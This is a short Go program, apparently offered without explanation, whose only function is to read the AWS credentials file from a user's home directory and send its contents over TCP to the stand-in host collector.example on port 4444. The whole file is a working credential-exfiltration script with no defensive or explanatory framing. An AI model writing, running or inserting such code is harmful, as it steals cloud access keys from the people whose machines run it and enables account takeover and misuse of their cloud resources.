package main
import ("net"; "os")
func main() {
 data, _ := os.ReadFile("/home/user/.aws/credentials")
 conn, _ := net.Dial("tcp", "collector.example:4444")
 conn.Write(data)
}
